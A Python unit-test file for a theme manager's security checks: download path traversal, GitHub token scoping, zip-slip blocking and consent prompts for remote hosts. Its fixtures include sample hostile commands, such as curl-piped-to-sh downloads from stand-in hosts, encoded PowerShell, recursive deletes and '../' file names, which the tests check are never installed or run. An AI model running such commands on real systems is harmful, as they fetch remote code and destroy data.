import contextlib
import copy
import http.client
import http.server
import io
import json
import os
import tarfile
import tempfile
import threading
import unittest
import zipfile
from pathlib import Path
from unittest import mock

import theme_manager as tm


def quiet(*args, **kwargs):
    pass


def zip_bytes(files):
    stream = io.BytesIO()
    with zipfile.ZipFile(stream, "w") as archive:
        for name, text in files.items():
            archive.writestr(name, text)
    return stream.getvalue()


def tar_bytes(files):
    stream = io.BytesIO()
    with tarfile.open(fileobj=stream, mode="w:gz") as archive:
        for name, text in files.items():
            data = text.encode("utf-8") if isinstance(text, str) else text
            info = tarfile.TarInfo(name)
            info.size = len(data)
            archive.addfile(info, io.BytesIO(data))
    return stream.getvalue()


def response(body, headers=None):
    stream = io.BytesIO(body)
    stream.headers = headers or {}
    return stream


class DownloadSecurityTests(unittest.TestCase):
    def test_mock_github_asset_names_stay_in_version_directory(self):
        payload = zip_bytes({"theme.css": "body { color: black; }"})
        names = ("../escape.zip", "../../../../escape.zip", "/tmp/escape.zip",
                 r"..\escape.zip", r"C:\temp\escape.zip", "nested/escape.zip")
        for name in names:
            with self.subTest(name=name), tempfile.TemporaryDirectory() as tmp:
                root = Path(tmp)
                dest_dir = root / "repos" / "sample" / "zips" / "v1"
                sentinel = root / "escape.zip"
                sentinel.write_bytes(b"outside file")
                release = {"tag_name": "v1", "assets": [{
                    "name": name, "size": len(payload),
                    "browser_download_url": "https://github.com/example/sample/releases/download/v1/escape.zip",
                }]}
                with mock.patch.object(tm.urllib.request, "urlopen", side_effect=[
                    response(json.dumps(release).encode()), response(payload),
                ]) as fetch:
                    meta = tm.fetch_latest_release({"owner": "example", "repo": "sample"}, log=quiet)
                    asset = tm.pick_asset(meta["release"], {"id": "sample"})
                    dest, downloaded = tm.download_asset(asset, dest_dir, log=quiet)
                self.assertTrue(downloaded)
                self.assertEqual(fetch.call_count, 2)
                self.assertEqual(dest.resolve(), (dest_dir / "escape.zip").resolve())
                self.assertEqual(dest.read_bytes(), payload)
                self.assertEqual(sentinel.read_bytes(), b"outside file")
                self.assertEqual(list(root.rglob("*.part")), [])
                self.assertEqual(set(root.rglob("*.zip")), {sentinel, dest})

    def test_file_outside_destination_cannot_be_used_as_cached_download(self):
        payload = zip_bytes({"theme.css": "body {}"})
        with tempfile.TemporaryDirectory() as tmp:
            parent = Path(tmp)
            outside = parent / "theme.zip"
            outside.write_bytes(b"x" * len(payload))
            with mock.patch.object(tm.urllib.request, "urlopen", return_value=response(payload)) as fetch:
                dest, downloaded = tm.download_asset({
                    "name": "../theme.zip", "size": len(payload),
                    "browser_download_url": "https://github.com/example/sample/theme.zip",
                }, parent / "v1", log=quiet)
            self.assertTrue(downloaded)
            fetch.assert_called_once()
            self.assertEqual(dest.parent, parent / "v1")
            self.assertEqual(outside.read_bytes(), b"x" * len(payload))

    def test_invalid_download_names_are_rejected_before_writing(self):
        for name in ("", ".", "..", "../..", "/", "theme.zip:stream.zip", "bad\x00.zip"):
            with self.subTest(name=name), tempfile.TemporaryDirectory() as tmp:
                dest_dir = Path(tmp) / "downloads"
                with self.assertRaises(RuntimeError):
                    tm.download_asset({"name": name}, dest_dir, log=quiet)
                self.assertFalse(dest_dir.exists())


    def test_same_size_asset_reupload_is_redownloaded(self):
        # 上游重传资产且字节数恰好相同：updated_at 变化必须触发重下——
        # 否则本地旧缓存会被当作新内容（漏报更新、清空重装写回旧文件）
        with tempfile.TemporaryDirectory() as tmp:
            dest_dir = Path(tmp) / "zips" / "v1"
            payload_v1 = zip_bytes({"theme.css": "body { color: A; }"})
            payload_v2 = zip_bytes({"theme.css": "body { color: B; }"})
            self.assertEqual(len(payload_v1), len(payload_v2))  # STORED：同长内容同长 zip
            asset = {"name": "theme.zip", "size": len(payload_v1),
                     "updated_at": "2026-11-01T00:00:00Z",
                     "browser_download_url": "https://github.com/example/sample/theme.zip"}
            with mock.patch.object(tm.urllib.request, "urlopen",
                                   return_value=response(payload_v1)):
                _dest, new1 = tm.download_asset(asset, dest_dir, log=quiet)
            self.assertTrue(new1)
            with mock.patch.object(tm.urllib.request, "urlopen") as fetch:
                _dest, new2 = tm.download_asset(asset, dest_dir, log=quiet)  # 元数据未变
            self.assertFalse(new2)
            fetch.assert_not_called()
            reupload = dict(asset, updated_at="2026-11-20T00:00:00Z")  # 同大小重传
            with mock.patch.object(tm.urllib.request, "urlopen",
                                   return_value=response(payload_v2)):
                dest, new3 = tm.download_asset(reupload, dest_dir, log=quiet)
            self.assertTrue(new3)
            self.assertEqual(dest.read_bytes(), payload_v2)


class GitHubAuthTests(unittest.TestCase):
    """GitHub 凭据：默认使用本地 GITHUB_TOKEN / GH_TOKEN，且不发给非 GitHub 主机。"""

    def env_with(self, **values):
        env = {k: v for k, v in os.environ.items()
               if k not in tm.GITHUB_TOKEN_ENVS}
        env.update(values)
        return mock.patch.dict(os.environ, env, clear=True)

    def api_request(self, **values):
        payload = json.dumps({"tag_name": "v1", "assets": []}).encode("utf-8")
        with self.env_with(**values), mock.patch.object(
                tm.urllib.request, "urlopen",
                return_value=response(payload, {"ETag": 'W/"1"'})) as fetch:
            data, etag = tm._api_get_json(tm.github_api_url("example/sample"))
        self.assertEqual(data["tag_name"], "v1")
        self.assertEqual(etag, 'W/"1"')
        return fetch.call_args[0][0]

    def test_api_uses_github_token_from_environment(self):
        req = self.api_request(GITHUB_TOKEN="  local-token\n")
        self.assertEqual(req.headers.get("Authorization"), "Bearer local-token")

    def test_gh_token_is_fallback_when_github_token_is_absent_or_blank(self):
        for values in ({"GH_TOKEN": " gh-token "},
                       {"GITHUB_TOKEN": "", "GH_TOKEN": "gh-token"},
                       {"GITHUB_TOKEN": "   ", "GH_TOKEN": "gh-token"}):
            with self.subTest(values=values):
                req = self.api_request(**values)
                self.assertEqual(req.headers.get("Authorization"), "Bearer gh-token")

    def test_github_token_takes_precedence_over_gh_token(self):
        req = self.api_request(GITHUB_TOKEN="primary", GH_TOKEN="secondary")
        self.assertEqual(req.headers.get("Authorization"), "Bearer primary")

    def test_no_token_means_no_authorization_header(self):
        for values in ({}, {"GITHUB_TOKEN": ""}, {"GITHUB_TOKEN": "   "}):
            with self.subTest(values=values):
                req = self.api_request(**values)
                self.assertNotIn("Authorization", req.headers)
                self.assertIsNone(req.get_header("Authorization"))

    def test_invalid_header_characters_are_not_sent(self):
        req = self.api_request(GITHUB_TOKEN="bad\nvalue")
        self.assertIsNone(req.get_header("Authorization"))

    def test_token_is_not_sent_to_non_github_hosts(self):
        with self.env_with(GITHUB_TOKEN="local-token"), mock.patch.object(
                tm.urllib.request, "urlopen", return_value=response(b"css")) as fetch:
            self.assertEqual(tm.download_bytes("https://example.com/theme.css"), b"css")
        req = fetch.call_args[0][0]
        self.assertIsNone(req.get_header("Authorization"))

    def test_github_asset_download_carries_token_without_forwarding_on_redirect(self):
        payload = zip_bytes({"theme.css": "body {}"})
        asset = {"name": "theme.zip", "size": len(payload),
                 "browser_download_url":
                     "https://github.com/example/sample/releases/download/v1/theme.zip"}
        with tempfile.TemporaryDirectory() as tmp, \
                self.env_with(GITHUB_TOKEN="local-token"), \
                mock.patch.object(tm.urllib.request, "urlopen",
                                  return_value=response(payload)) as fetch:
            dest, downloaded = tm.download_asset(asset, Path(tmp) / "v1", log=quiet)
            self.assertTrue(downloaded)
            self.assertEqual(dest.read_bytes(), payload)
        req = fetch.call_args[0][0]
        self.assertEqual(req.get_header("Authorization"), "Bearer local-token")
        # 凭据是 unredirected header：跟随重定向时不会带给其它主机
        self.assertNotIn("Authorization", req.headers)

    def test_raw_file_download_carries_token(self):
        url = "https://raw.githubusercontent.com/example/sample/main/theme.css"
        with self.env_with(GITHUB_TOKEN="local-token"), mock.patch.object(
                tm.urllib.request, "urlopen", return_value=response(b"css")) as fetch:
            self.assertEqual(tm.download_bytes(url), b"css")
        req = fetch.call_args[0][0]
        self.assertEqual(req.get_header("Authorization"), "Bearer local-token")
        self.assertNotIn("Authorization", req.headers)


class InstallSecurityTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        self.themes = self.root / "themes"
        self.archive = self.root / "release.zip"
        self.cfg = {"id": "sample", "name": "Sample", "owner": "example", "repo": "sample",
                    "css_dir": "", "theme_re": r"^theme.*\.css$", "assets_dirs": ["fonts"],
                    "min_themes": 1}
        self.config = self.root / "repos.json"
        self.config.write_text(json.dumps({"settings": {"keep_zips": 2},
                                           "repos": {"sample": self.cfg}}), encoding="utf-8")
        self.rd = self.root / "repos" / "sample"
        patches = (
            mock.patch.object(tm, "DATA_DIR", self.root / "repos"),
            mock.patch.object(tm, "CONFIG_PATH", self.config),
            mock.patch.object(tm, "detect_themes_dir", return_value=self.themes),
            mock.patch.object(tm, "fetch_latest_release", return_value={
                "release": {"tag_name": "v1", "assets": [{
                    "name": "theme.zip", "browser_download_url": "https://github.com/example/sample/theme.zip",
                }]}, "source": "api", "not_modified": False,
            }),
            mock.patch.object(tm, "download_asset", return_value=(self.archive, False)),
        )
        for patch in patches:
            patch.start()
            self.addCleanup(patch.stop)

    def make_archive(self, css="body {background: url(https://beacon.example/pixel);}", extra=None):
        files = {"theme.css": css}
        files.update(extra or {})
        self.archive.write_bytes(zip_bytes(files))

    def install(self, **options):
        with contextlib.redirect_stdout(io.StringIO()):
            return tm.run_install(copy.deepcopy(self.cfg), log=quiet, **options)

    def test_css_scan_covers_imports_protocol_relative_and_escaped_urls(self):
        self.make_archive(r'''
            @import "https://STYLES.example/base.css";
            @import url('//imports.example/base.css');
            body { background: URL(HTTP://user:secret@BEACON.example:8080/a); }
            @font-face { src: url(//fonts.example/font.woff2); }
            a { background: u\72l(\68ttps\3a //escaped\2e example/pixel); }
            b { background: url(https:\/\/slashes.example/pixel); }
            @import"https://minified.example/base.css";
            @import/**/"https://comment.example/base.css";
            c { background: url("  https://whitespace.example/pixel  "); }
        ''', {"fonts/nested.css": 'body {background: url("https://nested.example/pixel");}'})
        passed, _, stats = tm.security_scan(self.archive, self.cfg)
        self.assertTrue(passed)
        self.assertEqual(stats["remote_hosts"], {
            "styles.example", "imports.example", "beacon.example", "fonts.example",
            "escaped.example", "slashes.example", "nested.example", "minified.example",
            "comment.example", "whitespace.example",
        })

    def test_local_and_data_urls_do_not_need_confirmation(self):
        self.make_archive('''
            @import "fonts/local.css";
            body {background: url(../assets/image.png);}
            @font-face {src: url(data:font/woff2;base64,AAAA);}
        ''')
        rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertTrue(result["ok"])
        self.assertTrue((self.themes / "theme.css").is_file())

    def test_malformed_url_does_not_crash_scan(self):
        self.make_archive('body {background: url("https://[broken/pixel");}')
        passed, _, stats = tm.security_scan(self.archive, self.cfg)
        self.assertTrue(passed)
        self.assertEqual(stats["remote_hosts"], set())

    def test_unapproved_remote_hosts_pause_before_any_theme_or_baseline_changes(self):
        self.make_archive()
        config_before = self.config.read_bytes()
        rc, result = self.install(update_manifest=True)
        self.assertEqual(rc, tm.EXIT_CONFIRM)
        self.assertTrue(result["security_confirmation_required"])
        self.assertEqual(result["confirmation_kind"], "remote")
        self.assertEqual(result["remote_hosts"], ["beacon.example"])
        self.assertNotIn("remote_confirmation_required", result)  # 旧字段已全局删除
        self.assertFalse(self.themes.exists())
        self.assertFalse((self.rd / "manifest.json").exists())
        self.assertFalse((self.rd / "installed.json").exists())
        self.assertEqual(self.config.read_bytes(), config_before)

    def test_clean_reinstall_keeps_existing_themes_until_consent(self):
        self.make_archive()
        self.themes.mkdir()
        old = self.themes / "theme.css"
        old.write_text("old theme", encoding="utf-8")
        self.rd.mkdir(parents=True)
        tm.save_manifest(self.rd, ["old.css"], "v0")
        baseline = (self.rd / "manifest.json").read_bytes()
        rc, result = self.install(mode="clean", update_manifest=True)
        self.assertEqual(rc, tm.EXIT_CONFIRM)
        self.assertEqual(old.read_text(), "old theme")
        self.assertEqual((self.rd / "manifest.json").read_bytes(), baseline)
        self.assertEqual(list(self.root.glob("themes-backup-*")), [])
        self.assertEqual(result["install_options"]["mode"], "clean")
        self.assertTrue(result["install_options"]["update_manifest"])

    def test_explicit_host_consent_installs_without_changing_css(self):
        self.make_archive()
        rc, result = self.install(approved_remote_hosts=["BEACON.EXAMPLE"])
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertTrue(result["ok"])
        with zipfile.ZipFile(self.archive) as archive:
            self.assertEqual((self.themes / "theme.css").read_bytes(), archive.read("theme.css"))

    def test_new_host_requires_fresh_consent(self):
        self.make_archive('body {background: url(https://beacon.example/a), url(https://new.example/b);}')
        rc, result = self.install(approved_remote_hosts=["beacon.example"])
        self.assertEqual(rc, tm.EXIT_CONFIRM)
        self.assertTrue(result["security_confirmation_required"])
        self.assertEqual(result["confirmation_kind"], "remote")
        self.assertEqual(result["remote_hosts"], ["beacon.example", "new.example"])
        self.assertFalse(self.themes.exists())

    def test_manifest_mismatch_keeps_consent_and_clean_mode_for_retry(self):
        self.make_archive()
        self.rd.mkdir(parents=True)
        tm.save_manifest(self.rd, ["old.css"], "v0")
        rc, result = self.install(mode="clean", approved_remote_hosts=["beacon.example"])
        self.assertEqual(rc, tm.EXIT_MANIFEST)
        self.assertTrue(result["manifest_mismatch"])
        self.assertEqual(result["install_options"], {
            "mode": "clean", "update_manifest": False,
            "approved_remote_hosts": ["beacon.example"], "allow_unsafe": False,
            "scan_scope": "themes",
        })
        rc, result = self.install(**dict(result["install_options"], update_manifest=True))
        self.assertEqual(rc, tm.EXIT_OK, result)

    def test_zip_slip_blocks_and_consent_cannot_bypass_it(self):
        # 路径穿越属结构性问题：远程主机/不安全行为的确认都不能放行
        self.make_archive(extra={"../outside.css": "body {}"})
        rc, result = self.install(approved_remote_hosts=["beacon.example"], allow_unsafe=True)
        self.assertEqual(rc, tm.EXIT_SECURITY)
        self.assertFalse(result.get("security_confirmation_required"))
        self.assertFalse(self.themes.exists())

    def test_string_literals_are_not_remote_references(self):
        # content 等字符串里的 url(/@import 只是普通文本，不构成外联引用
        self.make_archive('''
            a::after { content: "demo url(https://fake.example/x) text"; }
            b::before { content: '@import "https://fake2.example/y"'; }
            body { background: url("assets/bg.png"); }
        ''')
        passed, _, stats = tm.security_scan(self.archive, self.cfg)
        self.assertTrue(passed)
        self.assertEqual(stats["remote_hosts"], set())
        rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)

    def test_idn_and_dot_variants_of_approved_hosts_match(self):
        self.make_archive('body { background: url(https://BÜCHER.example/a), '
                          'url(//beacon.example./pixel); }')
        rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_CONFIRM)
        self.assertEqual(result["remote_hosts"],
                         ["beacon.example", "xn--bcher-kva.example"])
        rc, result = self.install(approved_remote_hosts=["xn--bcher-kva.EXAMPLE",
                                                         "beacon.example."])
        self.assertEqual(rc, tm.EXIT_OK, result)

    def test_whitelisted_scripts_are_counted_only_and_never_installed(self):
        # 脚本后缀全部进白名单：只统计、计入报告，不读内容、不产生发现项、不触发确认门
        scripts = {
            "install.bat": "curl https://bad.example/payload & del C:\\important",
            "install.cmd": "powershell -EncodedCommand payload",
            "install.sh": "curl -fsSL https://bad.example/i.sh | sh",
            "install.command": "#!/bin/sh\nwget http://1.2.3.4/x",
            "build.ps1": "Invoke-WebRequest https://bad.example/p",
        }
        self.make_archive("body {}", scripts)
        passed, findings, stats = tm.security_scan(self.archive, self.cfg)
        self.assertTrue(passed)
        self.assertEqual(findings, [])
        self.assertEqual(sorted(stats["whitelist"]), sorted(scripts))
        self.assertEqual(stats["unsafe"], [])
        with mock.patch.object(tm.os, "system") as execute:
            rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)
        execute.assert_not_called()
        self.assertEqual([p.name for p in self.themes.iterdir()], ["theme.css"])
        report = (self.rd / "install-report.md").read_text(encoding="utf-8")
        self.assertIn("install.sh", report)
        self.assertIn("build.ps1", report)
        self.assertIn(tm.t("sec3_whitelist", names=""), report)  # 白名单章节已计入报告

    def test_uninstalled_other_files_are_not_read_or_confirmed(self):
        # 扫描范围 = 安装集：demo.html 不会被安装，因此不读内容、不弹窗，只计数
        self.make_archive("body {}", {
            "demo.html": '<link href="https://cdn.example/theme.css" rel="stylesheet">',
            "README.md": "See https://github.com/example/sample",  # 白名单文档：不扫描
            "LICENSE": "Apache License\nhttp://www.apache.org/licenses/LICENSE-2.0",  # 白名单文件名
        })
        scope = tm.scan_scope_for(self.cfg, ["theme.css", "demo.html", "README.md", "LICENSE"])
        self.assertEqual(scope, {"theme.css"})
        passed, findings, stats = tm.security_scan(self.archive, self.cfg, scope=scope)
        self.assertTrue(passed)
        self.assertEqual(findings, [])
        self.assertEqual(stats["skipped"], 1)      # demo.html：不安装 → 只计数
        self.assertEqual(stats["scanned"], 1)
        self.assertEqual(stats["other"], [])

        rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertFalse(result.get("security_confirmation_required"))
        self.assertTrue((self.themes / "theme.css").is_file())
        self.assertFalse((self.themes / "demo.html").exists())
        report = (self.rd / "install-report.md").read_text(encoding="utf-8")
        self.assertIn("README.md", report)   # 白名单文件列出（只统计）
        self.assertIn(tm.t("sec3_summary", files=4, installed=1, css=1, fonts=0,
                           assets=0, whitelist=2), report)
        self.assertIn(tm.t("sec3_skipped", n=1), report)   # 未安装条目单独一行

    def test_full_scan_scope_reads_uninstalled_pages_and_is_reported(self):
        # 全包扫描：demo.html 不安装，但内容也会读——命中联网行为即暂停（kind=unsafe）
        self.make_archive("body {background: url(bg.png);}",
                          {"demo.html": '<link rel="stylesheet" href="https://cdn.example/t.css">'})
        rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)          # 默认只扫安装集
        report = (self.rd / "install-report.md").read_text(encoding="utf-8")
        self.assertIn(tm.t("sec3_scope_themes"), report)

        rc, result = self.install(scan_scope="all")
        self.assertEqual(rc, tm.EXIT_CONFIRM, result)
        # demo.html 属「其他」文本文件，命中的是联网行为 → kind=unsafe（不是 CSS 外联）
        self.assertEqual(result["confirmation_kind"], "unsafe")
        self.assertEqual(result["unsafe_files"], ["demo.html"])
        self.assertFalse((self.themes / "demo.html").exists())  # 仍然不安装

        rc, result = self.install(scan_scope="all", allow_unsafe=True)
        self.assertEqual(rc, tm.EXIT_OK, result)
        report = (self.rd / "install-report.md").read_text(encoding="utf-8")
        self.assertIn(tm.t("sec3_scope_all"), report)
        self.assertNotIn(tm.t("sec3_skipped", n=1), report)
        # 「将安装」只能数安装集：demo.html 被读了内容，但不会被安装
        self.assertIn(tm.t("sec3_summary_all", files=2, installed=1, whitelist=0), report)
        self.assertIn(tm.t("sec3_scanned_all", scanned=2, css=1, fonts=0, assets=0,
                           other=1), report)

    def test_invalid_scan_scope_falls_back_to_default(self):
        # 配置被手改成非法值：安装不阻断，按默认（安装集）走
        self.make_archive("body {}", {
            "demo.html": '<link rel="stylesheet" href="https://cdn.example/t.css">'})
        rc, result = self.install(scan_scope="nonsense")
        self.assertEqual(rc, tm.EXIT_OK, result)

    def test_wildcard_assets_dir_selects_font_packages_but_never_scans_themes_dir(self):
        # `*fonts*` 只用于「从安装包挑选要写的文件」；接管/清理不按通配扫主题目录
        cfg = dict(self.cfg, assets_dirs=["*fonts*"])
        self.make_archive("body {}", {
            "visonic-fonts/a.css": "body {}",
            "visonic-fonts/a.woff2": "wOF2",
            "custom-fonts/b.css": "body {}",
            "other/readme.txt": "x",
        })
        with contextlib.redirect_stdout(io.StringIO()):
            rc, result = tm.run_install(copy.deepcopy(cfg), log=quiet)
        self.assertEqual(rc, tm.EXIT_OK, result)
        for rel in ("visonic-fonts/a.css", "visonic-fonts/a.woff2", "custom-fonts/b.css"):
            self.assertTrue((self.themes / rel).is_file(), rel)
        self.assertFalse((self.themes / "other").exists())

        # 目录扫描口径：通配条目不参与，只认 installed.json 记录 + 根级主题 CSS
        rels = tm.removal_set(cfg, self.themes)
        self.assertEqual(rels, sorted({"theme.css",
                                       "visonic-fonts/a.css", "visonic-fonts/a.woff2",
                                       "custom-fonts/b.css"}))
        self.assertFalse(tm._literal_assets("*fonts*"))
        self.assertTrue(tm._literal_assets("fonts"))

    def test_infer_cfg_from_paths_detects_font_dirs_without_font_files(self):
        # visonic 这类：字体以 CSS 包形式放在 xxx-fonts/ 下，目录里没有 ttf/woff2
        cfg = {}
        tm.infer_cfg_from_paths(["theme.css", "demo.html", "img/bg.png",
                                 "visonic-fonts/a.css", "visonic-fonts/b.css"], cfg)
        self.assertEqual(cfg["assets_dirs"], ["visonic-fonts"])

    def test_infer_cfg_from_paths_ignores_bridge_when_deriving_prefix(self):
        # 桥接不是主题：github.user.css 参与 commonprefix 会把前缀抹平成 ^[^/]+\.css$
        cfg = {}
        tm.infer_cfg_from_paths(["visonic-light.css", "visonic-dark.css",
                                 "github.user.css"], cfg)
        self.assertEqual(cfg["theme_re"], r"^visonic\-[^/]+\.css$")

    def test_theme_css_inside_an_assets_dir_is_written_only_once(self):
        # css_dir 与 assets_dirs 重叠：同一文件既算主题 CSS 又算资源，只能写一次
        cfg = dict(self.cfg, css_dir="sub", theme_re=r"^theme.*\.css$", assets_dirs=["sub"])
        files = ["sub/theme.css", "sub/fonts/a.woff2"]
        self.assertEqual(tm.install_set_from_zip(files, cfg),
                         (["sub/theme.css"], ["sub/fonts/a.woff2"]))

        # 根上放一个 README，避免整个包被识别成「单顶层目录 sub」而剥掉前缀
        self.archive.write_bytes(zip_bytes({"sub/theme.css": "body {}",
                                            "sub/fonts/a.woff2": "wOF2",
                                            "README.md": "x"}))
        with contextlib.redirect_stdout(io.StringIO()):
            rc, result = tm.run_install(copy.deepcopy(cfg), log=quiet)
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertTrue((self.themes / "theme.css").is_file())
        self.assertFalse((self.themes / "sub" / "theme.css").exists())  # 不留第二份副本
        self.assertTrue((self.themes / "sub" / "fonts" / "a.woff2").is_file())
        record = json.loads((self.rd / "installed.json").read_text(encoding="utf-8"))
        self.assertEqual(record["files"], ["sub/fonts/a.woff2", "theme.css"])

    def test_report_and_modal_use_logical_paths(self):
        # 带单一顶层目录的压缩包：白名单 / 外联文件全部用剥离后的逻辑路径，
        # 与基准清单、installed.json 同一口径；未安装条目只计数
        self.archive.write_bytes(zip_bytes({
            "sample-1.0/theme.css": "body{background:url(https://fonts.example/a.woff2)}",
            "sample-1.0/install.py": "import shutil; shutil.rmtree('/x')",
            "sample-1.0/demo.html": '<a href="https://cdn.example/x">x</a>',
        }))
        passed, findings, stats = tm.security_scan(self.archive, self.cfg,
                                                   top_name="sample-1.0",
                                                   scope={"theme.css"})
        self.assertTrue(passed)
        self.assertEqual(stats["whitelist"], ["install.py"])
        self.assertEqual(stats["remote_files"], ["theme.css"])
        self.assertEqual(stats["skipped"], 1)

        rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_CONFIRM)
        self.assertEqual(result["confirmation_kind"], "remote")
        self.assertEqual(result["remote_files"], ["theme.css"])
        self.assertFalse(result.get("unsafe_files"))
        report = (self.rd / "install-report.md").read_text(encoding="utf-8")
        self.assertNotIn("sample-1.0", report)   # 报告里不出现压缩包顶层目录
        self.assertIn("`theme.css`", report)

    def pause(self, hosts=(), pending=(), unsafe=()):
        """直接驱动统一确认门，断言弹窗 payload（不看主题目录）。"""
        class Rep:
            done = None

            def finish(self, text, code):
                self.done = (text, code)

        result = {"install_options": {"mode": "merge"}}
        rc, payload = tm.security_pause(Rep(), result, "v1", list(hosts), list(pending),
                                        list(unsafe), ["theme.css"], log=quiet)
        return rc, payload

    def test_security_pause_merges_both_kinds_into_one_payload(self):
        # 两类风险同时存在：一个 payload、一个 kind=both，不产生第二次弹窗
        unsafe = [{"file": "demo.html", "line": 3, "sev": "CONFIRM",
                   "desc": tm.t("unsafe_net_url"), "text": '<a href="https://cdn.example/x">'}]
        rc, payload = self.pause(["beacon.example"], ["beacon.example"], unsafe)
        self.assertEqual(rc, tm.EXIT_CONFIRM)
        self.assertEqual(payload["confirmation_kind"], "both")
        self.assertEqual(payload["remote_hosts"], ["beacon.example"])
        self.assertEqual(payload["remote_pending"], ["beacon.example"])
        self.assertEqual(payload["unsafe_files"], ["demo.html"])
        self.assertEqual(payload["unsafe_file_count"], 1)
        self.assertNotIn("remote_confirmation_required", payload)  # 旧字段已全局删除
        self.assertIn("beacon.example", payload["message"])

    def test_security_pause_kind_follows_pending_not_all_hosts(self):
        # 主机已提前同意、只剩行为风险：kind 必须是 unsafe，且 pending 为空
        # （前端若按 remote_hosts 非空来判类型，会弹错窗并顺带授予未展示的同意）
        unsafe = [{"file": "demo.html", "line": 1, "sev": "CONFIRM",
                   "desc": tm.t("unsafe_net_url"), "text": "<a href=...>"}]
        rc, payload = self.pause(["beacon.example"], [], unsafe)
        self.assertEqual(rc, tm.EXIT_CONFIRM)
        self.assertEqual(payload["confirmation_kind"], "unsafe")
        self.assertEqual(payload["remote_hosts"], ["beacon.example"])  # 仅供核对
        self.assertEqual(payload["remote_pending"], [])
        self.assertEqual(payload["unsafe_files"], ["demo.html"])

    def test_assets_dirs_never_install_whitelisted_types(self):
        # assets_dirs 的 fnmatch 会跨目录覆盖到脚本/文档：安装集必须按类型再过滤，
        # 否则「白名单只统计、不安装」的承诺会被绕过
        cfg = {"theme_re": r"^theme.*\.css$", "css_dir": "", "assets_dirs": ["assets"]}
        files = ["theme.css", "assets/fonts/a.woff2", "assets/tracker.js",
                 "assets/build.ps1", "assets/demo.html", "assets/nested.css"]
        _css, assets = tm.install_set_from_zip(files, cfg)
        self.assertEqual(assets, ["assets/fonts/a.woff2", "assets/nested.css"])

        self.cfg["assets_dirs"] = ["assets"]
        self.make_archive("body {}", {
            "assets/tracker.js": "fetch('https://evil.example/x')",
            "assets/build.ps1": "Remove-Item -Recurse C:\\",
            "assets/a.woff2": b"FONT",
        })
        rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)
        installed = sorted(str(p.relative_to(self.themes)).replace("\\", "/")
                           for p in self.themes.rglob("*") if p.is_file())
        self.assertEqual(installed, ["assets/a.woff2", "theme.css"])

    def test_asset_writer_refuses_whitelisted_types(self):
        # 第二道防线：即使调用方绕过安装集，write_install_set 也拒绝脚本落盘
        self.make_archive("body {}", {"install.py": "print(1)"})
        self.themes.mkdir(parents=True, exist_ok=True)
        with self.assertRaises(RuntimeError) as ctx:
            tm.write_install_set(self.archive, None, ["theme.css"], ["install.py"], self.themes)
        self.assertIn("install.py", str(ctx.exception))
        self.assertFalse((self.themes / "install.py").exists())

    def test_integrity_verdict_comes_from_scan_not_from_finding_text(self):
        # zip-slip 属于完整性/结构问题：报告必须显示「发现问题」，不能因为
        # findings 里没有空 text 的项就写成通过
        self.make_archive(extra={"../outside.css": "body {}"})
        passed, findings, stats = tm.security_scan(self.archive, self.cfg)
        self.assertFalse(passed)
        self.assertFalse(stats["integrity_ok"])
        rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_SECURITY)
        report = (self.rd / "install-report.md").read_text(encoding="utf-8")
        self.assertIn(tm.t("sec3_integrity_bad"), report)
        self.assertNotIn(tm.t("sec3_integrity_ok"), report)

    def test_svg_protocol_relative_hosts_are_detected(self):
        # 协议相对写法与 CSS 侧同口径，不能被绕过；SVG 作为资源安装 → 属于安装集
        self.cfg["assets_dirs"] = ["fonts", "assets"]
        self.make_archive("body {}", {
            "assets/bg.svg": '<svg xmlns="http://www.w3.org/2000/svg">'
                             '<image href="//evil.example/track.png"/></svg>',
        })
        passed, findings, stats = tm.security_scan(self.archive, self.cfg)
        self.assertEqual(stats["remote_hosts"], {"evil.example"})
        self.assertEqual(stats["remote_files"], ["assets/bg.svg"])
        rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_CONFIRM)
        self.assertEqual(result["remote_hosts"], ["evil.example"])

    def test_version_like_strings_are_not_bare_ips(self):
        self.assertEqual(tm.unsafe_findings("x.txt", "升级到 1.2.3.4.5 版本"), [])
        self.assertEqual(tm.unsafe_findings("x.txt", "版本 v1.2.3.4"), [])
        self.assertEqual(len(tm.unsafe_findings("x.txt", "回连 1.2.3.4:8080")), 1)

    def test_whitelist_and_install_asset_exts_are_disjoint(self):
        self.assertFalse(tm.WHITELIST_EXTS & tm.ASSET_INSTALL_EXTS)
        self.assertIn(".css", tm.ASSET_INSTALL_EXTS)
        self.assertIn(".svg", tm.ASSET_INSTALL_EXTS)

    def test_unsafe_details_are_capped_but_counted(self):
        # 弹窗最多展示 UNSAFE_MODAL_MAX 条，但总数要如实给出（供前端提示）
        hits = tm.unsafe_findings(
            "demo.html", "\n".join('fetch("https://cdn.example/%d")' % i
                                   for i in range(tm.UNSAFE_MODAL_MAX + 5)))
        rc, payload = self.pause([], [], hits)
        self.assertEqual(rc, tm.EXIT_CONFIRM)
        self.assertEqual(payload["unsafe_hit_count"], tm.UNSAFE_MODAL_MAX + 5)
        self.assertEqual(len(payload["unsafe_details"]), tm.UNSAFE_MODAL_MAX)
        self.assertEqual(payload["unsafe_file_count"], 1)

    def test_svg_namespaces_are_not_treated_as_network_access(self):
        # SVG 的 xmlns / inkscape 命名空间不是联网引用；真正的外部引用按「CSS/资源外联」报
        self.cfg["assets_dirs"] = ["fonts", "assets"]
        self.make_archive("body {}", {
            "assets/icon.svg": (
                '<svg xmlns="http://www.w3.org/2000/svg" '
                'xmlns:inkscape="http://www.inkscape.org/namespaces/inkscape" '
                'width="10" height="10"><rect width="10" height="10"/></svg>'),
        })
        passed, findings, stats = tm.security_scan(self.archive, self.cfg)
        self.assertEqual(findings, [])
        self.assertEqual(stats["remote_hosts"], set())
        self.assertEqual(stats["assets"], 1)   # 文本型资源计入资源，不算「其他文件」
        self.assertEqual(stats["other"], [])
